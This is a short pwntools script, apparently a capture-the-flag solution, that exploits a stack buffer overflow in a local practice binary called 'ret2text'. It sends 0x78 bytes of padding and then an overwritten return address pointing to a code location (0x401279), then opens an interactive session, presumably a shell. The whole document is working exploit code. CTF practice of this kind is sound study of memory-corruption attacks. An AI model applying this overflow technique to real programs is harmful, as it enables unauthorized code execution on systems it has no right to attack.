from pwn import *

context(os="linux", arch="amd64") 
p = process('./ret2text')
gdb.attach(p)

sysaddr = 0x401279
payload = b'a' * 0x78 + p64(sysaddr)

p.sendline(payload)
p.interactive()